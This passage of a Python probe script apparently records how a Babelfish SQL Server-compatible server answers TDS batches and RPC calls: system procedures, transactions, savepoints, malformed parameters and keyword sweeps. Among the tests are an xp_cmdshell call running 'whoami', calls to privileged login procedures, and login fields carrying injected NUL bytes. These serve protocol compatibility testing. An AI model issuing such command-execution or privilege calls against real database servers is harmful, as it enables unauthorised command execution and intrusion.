                "sp_datatype_info", "sp_datatype_info_100", "sp_helprole", "sp_helpuser",
                "sp_helpsrvrolemember", "sp_sproc_columns", "sp_reset_connection",
                "sp_server_info", "sp_spaceused", "sp_monitor", "xp_qv", "sp_helpindex",
                "sp_who2", "sp_fkeys", "sp_helpntgroup", "sp_columns", "sp_columns_100",
                "sp_set_session_context", "sp_describe_first_result_set", "sp_statistics",
                "sp_special_columns", "sp_column_privileges", "sp_table_privileges", "sp_pkeys",
                "sp_helpdb", "sp_configure", "sp_help", "sp_helptext", "sp_addlogin",
                "sp_oacreate", "sp_cursor", "sp_cursoropen", "sp_cursorfetch", "sp_execute",
                "sp_prepexec"]


class Forms:
    """Statements and calls of one database on a connection that is opened again as needed."""

    def __init__(self, run, tag, database):
        self.run, self.tag, self.database, self.count = run, tag, database, 0
        self.c = open_plain(run, f"{tag}_{database}", database=database)

    def connection(self):
        if self.c.closed:
            self.count += 1
            self.c = open_plain(self.run, f"{self.tag}_{self.database}_{self.count}",
                                database=self.database)
        return self.c

    def sql(self, text):
        sql(self.connection(), text, timeout=45)

    def call(self, proc, params, label):
        self.connection().request(RPC, rpc(proc, params), label=label, timeout=45)


@group
def g_procedure_forms(run):
    for database in ("master", "northwind"):
        f = Forms(run, "forms", database)
        for name in QUALIFIED:
            f.sql(f"EXEC {name}")
        for name in SYSTEM_FORMS:
            f.sql(f"EXEC {name}")
            f.sql(f"EXEC {name} 'a'")
        f.sql("EXEC master..sp_executesql N'SELECT 1'")
        for name in RPC_NAMES:
            f.call(name, [], f"rpc {name}")
        for name in RPC_EXISTING:
            f.call(name, [], f"rpc {name}")
        finish(f.c)
    f = Forms(run, "arguments", "northwind")
    for argument in ARGUMENTS:
        f.sql(f"EXEC nope {argument}")
    for name in ODD_NAMES:
        f.sql(f"EXEC {name}")
    for text in BARE:
        f.sql(text)
    for text in ["EXECUTE nope", "execute dbo.nope 1", "exec NOPE 'a'", "EXEC @rc = nope",
                 "EXEC nope 'a'; SELECT 1", "EXEC nope 'a' SELECT 1", "EXEC (N'SELECT 1')"]:
        f.sql(text)
    finish(f.c)
    f = Forms(run, "types", "northwind")
    for word, value in typed_params().items():
        f.call("nope", [value], f"type {word}")
    for word, value in typed_params("@Arg").items():
        f.call("nope", [value], f"named {word}")
    mixed = [p_nvarchar("", "x"), p_int("@b", 1), p_int("", None)]
    f.call("nope", mixed, "mixed")
    f.call("nope", [p_int("", None, status=1)], "output")
    f.call("nope", [raw_param("", 0x26, bytes([4, 4, 1, 0, 0, 0]), status=2)], "default")
    f.call("nope", [p_nvarchar("a", "x")], "name without @")
    for kind, value in sorted(FIXED_TYPES.items()):
        f.call("nope", [raw_param("", kind, value)], f"fixed {kind:02x}")
    f.call("nope", [p_int("@a", 1), raw_param("@b", 0x38, bytes(4))], "fixed second")
    f.call("sp_who", [raw_param("", 0x38, bytes(4))], "fixed known")
    for name, params in [("xp_cmdshell", [p_nvarchar("", "whoami")]),
                         ("sp_helprotect", [p_nvarchar("", "a")]),
                         ("sp_cursor", [p_int("", 1)]), ("nope", [p_nvarchar("", "x")] * 14)]:
        f.call(name, params, f"with {name}")
    for number in range(18):
        f.call(number, [], f"proc id {number}")
    f.call(14, [p_int("", 1)], "proc id 14 with one")
    finish(f.c)


@group
def g_procedure_held(run):
    for database in ("master", "northwind"):
        f = Forms(run, "held", database)
        for text in ["EXEC usp_GetOrders", "EXEC dbo.usp_GetOrders 42, N'open'",
                     "EXEC master..sp_hostinfo", "EXEC master.dbo.sp_hostinfo 1",
                     "EXEC msdb.dbo.sp_report_status @job_name = N'backup', @count = 3000000000",
                     "exec sys.xp_readfiles 0x0102, 2.75, -7", "EXEC tempdb.dbo.[usp Report]",
                     "EXEC reporting.usp_Totals", "EXEC crm..usp_Totals",
                     "EXECUTE northwind.sys.sp_zzz NULL", "usp_Cleanup", "usp_Cleanup 'now', 5",
                     "sp_PurgeLog", "EXEC sp_addserver 'x', 'local'",
                     "EXEC Sp_AddLogin N'x', N'y'", "EXEC sp_who", "EXEC master..sp_who",
                     "EXEC master.dbo.sp_databases", "EXEC master..sp_linkedservers",
                     "EXEC dbo.sp_helprolemember"]:
            f.sql(text)
        for name, params in [("usp_GetOrders", [p_int("@id", 7), p_nvarchar("@s", "open")]),
                             ("dbo.usp_GetOrders", []), ("master..sp_hostinfo", []),
                             ("msdb.dbo.usp_x", [p_int("", 1)]), ("sp_PurgeLog", []),
                             ("Sp_AddLogin", [p_nvarchar("", "x")]), ("sp_databases", []),
                             ("master..sp_linkedservers", []), ("sp_helprole", []),
                             ("sp_server_info", []), ("sp_reset_connection", [])]:
            f.call(name, params, f"rpc {name}")
        finish(f.c)


# T-SQL transaction names and save points in batches, and the descriptor of a nested begin.
TRANSACTIONS = [
    ["BEGIN TRAN", "SAVE TRAN a", "SELECT @@TRANCOUNT", "ROLLBACK TRAN a", "SELECT @@TRANCOUNT",
     "ROLLBACK", "SELECT @@TRANCOUNT"],
    ["BEGIN TRAN t1", "ROLLBACK TRAN T1", "SELECT @@TRANCOUNT", "ROLLBACK TRAN t1",
     "SELECT @@TRANCOUNT"],
    ["ROLLBACK TRAN zz", "SAVE TRAN a", "SAVE TRANSACTION", "SAVE TRAN", "ROLLBACK TRAN a",
     "SELECT @@TRANCOUNT", "ROLLBACK WORK a", "ROLLBACK a", "COMMIT TRAN a"],
    ["BEGIN TRAN", "BEGIN TRAN", "SAVE TRAN s", "SELECT @@TRANCOUNT", "ROLLBACK TRAN s",
     "SELECT @@TRANCOUNT", "COMMIT TRAN whatever", "SELECT @@TRANCOUNT", "COMMIT",
     "SELECT @@TRANCOUNT"],
    ["BEGIN TRAN [My T]", "ROLLBACK TRAN [My T]", "BEGIN TRAN @n", "SAVE TRAN [s p]",
     "BEGIN TRAN", "ROLLBACK TRAN [s p]", "SELECT @@TRANCOUNT", "ROLLBACK TRAN [S P]"],
    ["BEGIN TRAN a", "BEGIN TRAN b", "ROLLBACK TRAN b", "SELECT @@TRANCOUNT", "ROLLBACK TRAN a",
     "SELECT @@TRANCOUNT"],
    ["BEGIN TRAN", "SAVE TRAN a", "SAVE TRAN a", "SAVE TRAN b", "ROLLBACK TRAN a",
     "ROLLBACK TRAN b", "ROLLBACK TRAN a", "SELECT @@TRANCOUNT", "ROLLBACK TRAN a",
     "ROLLBACK TRAN a", "SELECT @@TRANCOUNT", "COMMIT"],
    ["BEGIN TRAN; SAVE TRAN a", "ROLLBACK TRAN a; SELECT @@TRANCOUNT",
     "save tran a; rollback tran a", "COMMIT"],
    ["BEGIN TRAN aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa",
     "ROLLBACK TRAN aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa",
     "BEGIN TRAN aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa", "COMMIT", "BEGIN TRAN", "SAVE TRAN 'x'",
     "SAVE TRAN @v", "SAVE WORK a", "ROLLBACK TRAN 'x'", "SELECT @@TRANCOUNT", "ROLLBACK"],
    ["SAVE TRAN a", "BEGIN TRAN", "SAVE TRAN a", "COMMIT", "BEGIN TRAN", "ROLLBACK TRAN a",
     "SELECT @@TRANCOUNT", "ROLLBACK"],
    ["BEGIN TRAN", "SELECT 1; SELECT 2", "SELECT @@TRANCOUNT", "COMMIT", "BEGIN TRAN",
     "SELECT 1 AS x", "SELECT @@TRANCOUNT", "COMMIT", "SELECT @@TRANCOUNT"],
    ["BEGIN TRAN", "EXEC nope", "SELECT @@TRANCOUNT", "BEGIN TRAN", "EXEC sp_helprotect",
     "SELECT @@TRANCOUNT", "ROLLBACK"],
]


@group
def g_savepoints(run):
    for number, steps in enumerate(TRANSACTIONS):
        c = open_plain(run, f"savepoints_{number}", database="northwind")
        for text in steps:
            sql(c, text, timeout=10)
        finish(c)

    c = open_plain(run, "nested_tm", database="northwind")
    for label, request in [("begin", (5, b"\x00\x00")), ("begin again", (5, b"\x00\x00")),
                           ("commit", (7, b"\x00\x00")), ("commit again", (7, b"\x00\x00")),
                           ("begin after", (5, b"\x00\x00")), ("begin third", (5, b"\x00\x00")),
                           ("rollback", (8, b"\x00\x00")), ("begin new", (5, b"\x00\x00")),
                           ("commit new", (7, b"\x00\x00"))]:
        c.request(TM, tm_request(*request), label=label, timeout=5)
    for text in ["BEGIN TRAN", "BEGIN TRAN"]:
        sql(c, text)
    for label, request in [("begin over batch", (5, b"\x00\x00")),
                           ("save s", (9, name_of("s"))),
                           ("rollback s", (8, name_of("s") + b"\x00")),
                           ("rollback all", (8, b"\x00\x00"))]:
        c.request(TM, tm_request(*request), label=label, timeout=5)
    finish(c)


# Edges the other groups leave: long names, large numbers, text outside ASCII, row limits,
# handles that are none, names with a NUL, and the framing of TDS 7.1.
@group
def g_corners(run):
    long_name = "a" * 63 + "b"
    c = open_plain(run, "corners", database="northwind")
    for text in [f"SELECT {long_name}", f"SELECT * FROM {long_name}", "SELECT 2147483647",
                 "SELECT 2147483648", "SELECT -2147483648", "SELECT * FROM 5",
                 "SELECT * FROM dbo.#foo", "SELECT * FROM #foo", "SELECT '\u20ac'",
                 "SELECT N'\u20ac'", "SELECT '\u00e9\u00fc'", "SELECT '\u0142'",
                 "SELECT 1 AS x", "SELECT 1.5", "SELECT 'a' AS y"]:
        sql(c, text)
    finish(c)

    c = open_plain(run, "rowcount", database="northwind")
    for text in ["SET ROWCOUNT 1", "SELECT name FROM sys.databases", "SELECT * FROM dbo.shipments",
                 "EXEC sp_databases", "EXEC sp_tables", "SELECT 1", "SELECT @@VERSION",
                 "SET ROWCOUNT 2", "SELECT name FROM sys.databases", "SET ROWCOUNT 3",
                 "SELECT name FROM sys.databases", "SET ROWCOUNT 0",
                 "SELECT name FROM sys.databases", "SET ROWCOUNT 1", "SET NOCOUNT ON",
                 "SELECT name FROM sys.databases", "SET NOCOUNT OFF"]:
        sql(c, text)
    c.request(RPC, rpc(10, [p_nvarchar("", "SELECT name FROM sys.databases")]), label="rpc rowcount")
    sql(c, "SET ROWCOUNT 0")
    finish(c)

    c = open_plain(run, "set_values", database="northwind")
    for text in ["SET NOCOUNT 1", "SET NOCOUNT TRUE", "SET ANSI_NULLS 1", "SET XACT_ABORT 0",
                 "SET ARITHABORT 'on'", "SET QUOTED_IDENTIFIER abc", "SET ROWCOUNT ON",
                 "SET TEXTSIZE ON", "SET ROWCOUNT -1", "SELECT name FROM sys.databases"]:
        sql(c, text)
    finish(c)

    c = open_plain(run, "handles", database="northwind")
    for handle in (-1, -2147483648, 2147483647, 0, 100000):
        c.request(RPC, rpc(12, [p_int("", handle)]), label=f"execute {handle}")
        c.request(RPC, rpc(15, [p_int("", handle)]), label=f"unprepare {handle}")
    for label, params in [("execute null", [p_int("", None)]),
                          ("execute text", [p_nvarchar("", "1")]),
                          ("prepare and run", [p_int("", None, status=1), p_nvarchar("", None),
                                               p_nvarchar("", "SELECT 9")])]:
        c.request(RPC, rpc(13 if label.startswith("prepare") else 12, params), label=label)
    finish(c)

    for label, kw in [("nul_user", {"user": "sa\x00x"}),
                      ("nul_user_good", {"user": USER + "\x00x"}),
                      ("nul_password", {"password": PASSWORD + "\x00x"}),
                      ("nul_database", {"database": "north\x00wind"}),
                      ("nul_app", {"app": "a\x00b"}), ("nul_server", {"server": "a\x00b"})]:
        c = open_plain(run, label, **kw)
        finish(c, 1.0)

    for version, tag in [(V71, "71"), (V74, "74")]:
        c = open_plain(run, f"prepare_{tag}", database="northwind", version=version)
        c.request(RPC, rpc(11, [p_int("", None, status=1), p_nvarchar("", None),
                                p_nvarchar("", "SELECT 9"), p_int("", 1)], version=version),
                  label="sp_prepare")
        c.request(RPC, rpc(13, [p_int("", None, status=1), p_nvarchar("", None),
                                p_nvarchar("", "SELECT 9")], version=version), label="sp_prepexec")
        finish(c)


# --------------------------------------------------------------------------------------------
# Sweeps: thousands of one-line statements about names. Each answer is kept as one line, and
# only where it is not the one an unknown name gets, so that the files stay small.
def outcome(payload):
    """An answer in a line: the number and message of its first error, else its first token."""
    if payload[:1] == b"\xaa":
        error = lone_error(payload)
        if error:
            return f"{error[0]}: {error[3]}"
        number = struct.unpack_from("<I", payload, 3)[0]
        length = struct.unpack_from("<H", payload, 9)[0]
        message = payload[11:11 + 2 * length].decode("utf-16-le", "replace")
        return f"{number}: {message} (and more)"
    return f"@{payload[:1].hex()}" if payload else "closed or silent"


class Sweep:
    def __init__(self, run, tag, database):
        self.run, self.tag, self.database = run, tag, database
        self.count = 0
        self.c = open_plain(run, f"sweep_{tag}", database=database)

    def ask(self, text, timeout=45):
        if self.c.closed:
            self.count += 1
            self.c = open_plain(self.run, f"sweep_{self.tag}_{self.count}", database=self.database)
        payload, _ = sql(self.c, text, timeout=timeout)
        # Thousands of exchanges are not worth keeping byte for byte.
        self.c.events.clear()
        return payload


def keep(run, name, meta, **body):
    with open(os.path.join(run.out, f"{name}.json"), "w", encoding="utf-8") as f:
        json.dump(dict(meta=meta, **body), f, indent=1, sort_keys=True)
        f.write("\n")


@group
def g_sweep_names(run):
    """`EXEC name` and `EXEC name 'a'` for every system procedure name there is a question
    about, and the names the catalog itself lists."""
    sweep = Sweep(run, "names", "northwind")

    def rows(query):
        return [[v for v in body] for token, body in typed(sweep.ask(query), V74) if token == "row"]

    functions = [r[0] for r in rows(
        "SELECT DISTINCT CAST(proname AS nvarchar(128)) FROM pg_catalog.pg_proc ORDER BY 1")]
    types = [r[0] for r in rows(
        "SELECT DISTINCT CAST(typname AS nvarchar(128)) FROM pg_catalog.pg_type ORDER BY 1")]
    schemas = [r[0] for r in rows(
        "SELECT CAST(nspname AS nvarchar(128)) FROM pg_catalog.pg_namespace "
        "WHERE nspname NOT LIKE 'pg[_]temp%' AND nspname NOT LIKE 'pg[_]toast%' ORDER BY 1")]
    own = [[r[0], r[1]] for r in rows(
        "SELECT CAST(n.nspname AS nvarchar(128)), CAST(p.proname AS nvarchar(128)) FROM "
        "pg_catalog.pg_proc p, pg_catalog.pg_namespace n WHERE p.pronamespace = n.oid AND "
        "n.nspname NOT IN ('sys', 'pg_catalog', 'information_schema', 'information_schema_tsql') "
        "ORDER BY 1, 2")]
    asked = list(names.SYSTEM_PROCEDURES)
    known = {n.lower() for n in asked}
    asked += [n for n in functions if n.lower().startswith(("sp_", "xp_")) and n.lower() not in known]
    answers = {}
    for database in ("northwind", "master"):
        sweep = Sweep(run, f"names_{database}", database)
        found = answers[database] = {}
        for name in asked:
            for text, listed in ((f"EXEC {name}", ""), (f"EXEC {name} 'a'", "unknown")):
                said = outcome(sweep.ask(text))
                if said != f"33557097: procedure {name.lower()}({listed}) does not exist":
                    found[text] = said
        sweep.c.close()
    keep(run, "sweep_names", run.meta, functions=" ".join(functions), types=" ".join(types),
         schemas=schemas, outside_server_schemas=own, asked=" ".join(asked), answers=answers)


@group
def g_sweep_words(run):
    """Every word of the lexer alone, with an argument, after SELECT and after EXEC."""
    sweep = Sweep(run, "words", "northwind")
    answers = {}
    for word in names.KEYWORDS:
        for text, ordinary in (
                (word, f"33557097: procedure {word}() does not exist"),
                (f"{word} zzz", f"33557097: procedure {word}(unknown) does not exist"),
                (f"SELECT {word}", f'33557097: column "{word}" does not exist'),
                (f"EXEC {word}", f"33557097: procedure {word}() does not exist")):
            said = outcome(sweep.ask(text, timeout=5))
            if said != ordinary:
                answers[text] = said
    sweep.c.close()
    keep(run, "sweep_words", run.meta, asked=" ".join(names.KEYWORDS), answers=answers)


# --------------------------------------------------------------------------------------------
# What a request that is refused before anything runs does to an open transaction and to the
# connection; what the reset bit does to prepared handles; names and words that are read in
# ways of their own; and the edges of names, batches and save points.
def refused_calls():
    """(label, RPC message): calls refused before any statement runs."""
    bad_type = raw_param("@p", 0x1F, b"")
    return [
        ("unknown handle", rpc(12, [p_int("", 77)])),
        ("unknown database", rpc("nosuch..foo", [])),
        ("unknown schema", rpc("nosuch.foo", [])),
        ("empty name", rpc("", [])),
        ("missing procedure", rpc("nope", [])),
        ("refused procedure", rpc("sp_addlogin", [])),
        ("unknown type", rpc(10, [p_nvarchar("", "SELECT 1"), bad_type])),
        ("execute nothing", rpc(12, [])),
        ("executesql nothing", rpc(10, [])),
        ("handle not int", rpc(12, [p_nvarchar("", "1")])),
        ("statement not text", rpc(10, [p_int("", 1)])),
        ("unknown proc id", rpc(99, [])),
        ("proc id 14", rpc(14, [])),
        ("proc id 16", rpc(16, [])),
    ]


@group
def g_refused_in_transaction(run):
    for transaction in (True, False):
        for label, message in refused_calls():
            tag = "in" if transaction else "out"
            c = open_plain(run, f"refused_{tag}_{label.replace(' ', '_')}", database="northwind")
            if transaction:
                sql(c, "BEGIN TRAN")
            c.request(RPC, message, label=label, timeout=5)
            for _ in range(3):
                if not c.closed:
                    sql(c, "SELECT @@TRANCOUNT", timeout=5)
            finish(c)

    # The same names in a batch.
    for text in ["EXEC nosuch..foo", "EXEC nosuch.foo", "EXEC ''", "EXEC nope",
                 "EXEC sp_addlogin 'a'"]:
        c = open_plain(run, f"refused_batch_{len(run.done)}", database="northwind")
        sql(c, "BEGIN TRAN")
        sql(c, text, timeout=30)
        for _ in range(3):
            if not c.closed:
                sql(c, "SELECT @@TRANCOUNT", timeout=5)
        finish(c)

    c = open_plain(run, "reset_prepared", database="northwind")
    def prepexec(text):
        return rpc(13, [p_int("", None, status=1), p_nvarchar("", None), p_nvarchar("", text)])
    c.request(RPC, prepexec("SELECT 1"), label="prepexec", timeout=5)
    c.request(RPC, prepexec("SELECT 2"), label="prepexec 2", timeout=5)
    c.request(BATCH, batch("SELECT 3"), label="reset batch", timeout=5, status_extra=RESET)
    c.request(RPC, rpc(12, [p_int("", 1)]), label="execute 1", timeout=5)
    c.request(RPC, rpc(12, [p_int("", 2)]), label="execute 2", timeout=5)
    c.request(RPC, prepexec("SELECT 4"), label="prepexec after", timeout=5)
    c.request(RPC, rpc(12, [p_int("", 1)]), label="execute 1 again", timeout=5)
    c.request(RPC, rpc(12, [p_int("", 3)]), label="execute 3", timeout=5)
    c.request(RPC, prepexec("SELECT 5"), label="prepexec more", timeout=5)
    c.request(RPC, rpc(15, [p_int("", 3)]), label="unprepare 3", timeout=5)
    c.request(RPC, rpc(11, [p_int("", None, status=1), p_nvarchar("", None),
                            p_nvarchar("", "SELECT 6"), p_int("", 1)]), label="prepare", timeout=5,
              status_extra=RESET)
    c.request(RPC, prepexec("SELECT 7"), label="prepexec last", timeout=5)
    finish(c)


BARE_PROCEDURES = ["sp_databases", "sp_databases;", "sp_who", "sp_helpdb", "sp_tables",
                   "sp_helpuser", "sp_server_info", "sp_datatype_info"]


@group
def g_edges(run):
    for database in ("master", "northwind"):
        c = open_plain(run, f"bare_{database}", database=database)
        for text in BARE_PROCEDURES:
            sql(c, text, timeout=90)
        for text in ["EXEC foo n'x'", "EXEC foo N'x'", "EXEC foo@bar", "EXEC pg_toast.foo",
                     "EXEC master.nosuch.foo", "EXEC tempdb.nosuch.foo", "EXEC northwind.nosuch.foo",
                     "EXEC master.public.foo", "EXEC public.foo"]:
            sql(c, text, timeout=60)
        for name in ["public.foo", "pg_toast.foo", "master.nosuch.foo", "foo@bar", "a b"]:
            c.request(RPC, rpc(name, []), label=f"rpc {name}", timeout=60)
        finish(c)

    c = open_plain(run, "comments", database="northwind")
    for text in ["/*", "/* x", "select 1 /*", "/* a */", "--", "select 1 as N", "SELECT 1 AS Nn",
                 "select @@version as Version", "SELECT 'a' AS Tag", "BEGIN TRAN select",
                 "BEGIN TRAN from", "SELECT @@TRANCOUNT"]:
        sql(c, text)
    finish(c)

    c = open_plain(run, "rowcount_values", database="northwind")
    for text in ["SET ROWCOUNT 2147483648", "SELECT name FROM sys.databases",
                 "SET ROWCOUNT '1'", "SELECT name FROM sys.databases",
                 "SET ROWCOUNT 2147483647", "SELECT name FROM sys.databases",
                 "SET ROWCOUNT 0"]:
        sql(c, text)
    finish(c)

    c = open_plain(run, "executesql_savepoint", database="northwind")
    sql(c, "BEGIN TRAN")
    for text in ["ROLLBACK TRAN b", "SAVE TRAN a", "ROLLBACK TRAN a", "ROLLBACK TRAN b"]:
        c.request(RPC, rpc(10, [p_nvarchar("", text)]), label=f"rpc {text}", timeout=5)
    sql(c, "SELECT @@TRANCOUNT")
    sql(c, "ROLLBACK")
    finish(c)

    # Names of transaction-manager requests: 32 characters are 64 bytes.
    for length in (32, 33, 40, 127):
        for kind, label in ((9, "save"), (5, "begin"), (7, "commit"), (8, "rollback"),
                            (7, "commit_begin")):
            c = open_plain(run, f"tm_{label}_{length}", database="northwind")
            if kind != 5:
                c.request(TM, tm_request(5, b"\x00\x00"), label="begin", timeout=5)
            payload = name_of("n" * length)
            body = {5: b"\x00" + payload, 9: payload}.get(kind, payload + b"\x00")
            if label == "commit_begin":
                body = b"\x00\x01\x00" + payload
            c.request(TM, tm_request(kind, body), label=label, timeout=5)
            for _ in range(3):
                if not c.closed:
                    sql(c, "SELECT @@TRANCOUNT", timeout=5)
            finish(c)


@group
def g_sweep_relations(run):
    """`SELECT * FROM word` and a call by name of every word of the lexer."""
    sweep = Sweep(run, "relations", "northwind")
    answers, calls = {}, {}
    for word in names.KEYWORDS:
        said = outcome(sweep.ask(f"SELECT * FROM {word}", timeout=5))
        if said != f'33557097: relation "{word}" does not exist':
            answers[word] = said
    for number, word in enumerate(names.KEYWORDS):
        if sweep.c.closed:
            sweep = Sweep(run, f"relations_{number}", "northwind")
        payload, _ = sweep.c.request(RPC, rpc(word, []), timeout=5)
        sweep.c.events.clear()
        said = outcome(payload)
        if said != f"33557097: procedure {word}() does not exist":
            calls[word] = said
    sweep.c.close()
    keep(run, "sweep_relations", run.meta, asked=" ".join(names.KEYWORDS), answers=answers,
         calls=calls)


# --------------------------------------------------------------------------------------------
# The conditions of the recorded answers: every request that one of them is compiled from, asked
# again in every database of the persona and by clients of every protocol version. compile.py
# gives an answer to every database only where these say that the database makes no
# difference, and the replay holds the engine to every one of them.
CONDITION_DATABASES = ("master", "northwind", "tempdb", "msdb")
CONDITION_VERSIONS = (("7.1", V71), ("7.2", V72), ("7.3A", 0x730A0003), ("7.3B", V73B))
# The second instance of the same image, asked by protocol version while the first is asked
# by database: two servers, so neither is seen in the other's sessions.
SECOND = os.environ.get("PROBE_SECOND") or TLS


def ask_alone(request, database, version, host):
    """The answer to one request on a connection of its own (no state is carried over)."""
    c = Conversation("condition", host)
    try:
        c.request(PRELOGIN, std_prelogin(encrypt=2))
        login, _ = c.request(LOGIN7, login7(USER, PASSWORD, database=database, version=version),
                             timeout=60)
        # LOGINACK: a server without the database would answer every request with nothing.
        if b"\xad" not in login or c.closed:
            raise SystemExit(f"conditions: no login to {database!r} on {host}")
        headers = all_headers() if version >= V72 else b""
        for body in request.get("setup", []):
            c.request(RPC, headers + bytes.fromhex(body), timeout=30)
        if request["kind"] == "batch":
            payload, _ = sql(c, request["text"], version=version, timeout=30)
        else:
            payload, _ = c.request(RPC, headers + bytes.fromhex(request["body"]), timeout=30)
    finally:
        c.close()
    return payload


@group
def g_conditions(run):
    asked = requests(run.out)
    answers = [{} for _ in asked]
    failed = []

    def ask_all(passes, host):
        try:
            seed(Run(), host)
            # One pass after the other, each in the order the requests were first recorded, so
            # that what one request creates a later one drops again in every pass alike.
            for tag, version in passes:
                for request, said in zip(asked, answers):
                    database = request["database"] if tag.startswith("7") else tag
                    said[tag] = ask_alone(request, database, version, host)
                print(f"conditions: {tag} done", flush=True)
        except BaseException as why:  # noqa: B036 -- told to the thread that waits
            failed.append(why)

    second = threading.Thread(target=ask_all, args=(CONDITION_VERSIONS, SECOND))
    second.start()
    ask_all([(database, V74) for database in CONDITION_DATABASES], PLAIN)
    second.join()
    if failed:
        raise failed[0]
    payloads, numbers = [], {}
    for request, said in zip(asked, answers):
        request["answers"] = {}
        for tag, payload in said.items():
            if payload not in numbers:
                numbers[payload] = len(payloads)
                payloads.append(payload.hex())
            request["answers"][tag] = numbers[payload]
    with open(os.path.join(run.out, "conditions.json"), "w", encoding="utf-8") as f:
        # One request and one answer a line.
        f.write('{"meta": ' + json.dumps(run.meta) + ',\n"requests": [\n')
        f.write(",\n".join(json.dumps(r, sort_keys=True) for r in asked))
        f.write('\n],\n"payloads": [\n')
        f.write(",\n".join(json.dumps(p) for p in payloads))
        f.write("\n]}\n")


# Groups that are not run unless named: `conditions` reads what the client programs left.
NAMED_ONLY = {"conditions"}


def main():
    out = sys.argv[1]
    wanted = sys.argv[2:] or [name for name in GROUPS if name not in NAMED_ONLY]
    os.makedirs(out, exist_ok=True)
    meta = {
        "reference": os.environ.get("LAB_REFERENCE", "unknown"),
        "captured": time.strftime("%Y-%m-%dT%H:%M:%SZ", time.gmtime()),
        "client": "lab/refs/babelfish-5.4.0/capture/probe.py",
    }
    for name in wanted:
        run = Run()
        run.out, run.meta = out, meta
        started = time.time()
        try:
            GROUPS[name](run)
        except Exception as err:  # noqa: BLE001 - a group that breaks is reported, not hidden
            print(f"{name}: FAILED {type(err).__name__}: {err}", file=sys.stderr)
            save(os.path.join(out, f"{name}.json"), run.done, dict(meta, failed=str(err)))
            raise
        if not name.startswith("sweep_") and name not in NAMED_ONLY:
            save(os.path.join(out, f"{name}.json"), run.done, meta)
        print(f"{name}: {len(run.done)} conversations in {time.time() - started:.1f}s", flush=True)


if __name__ == "__main__":
    main()
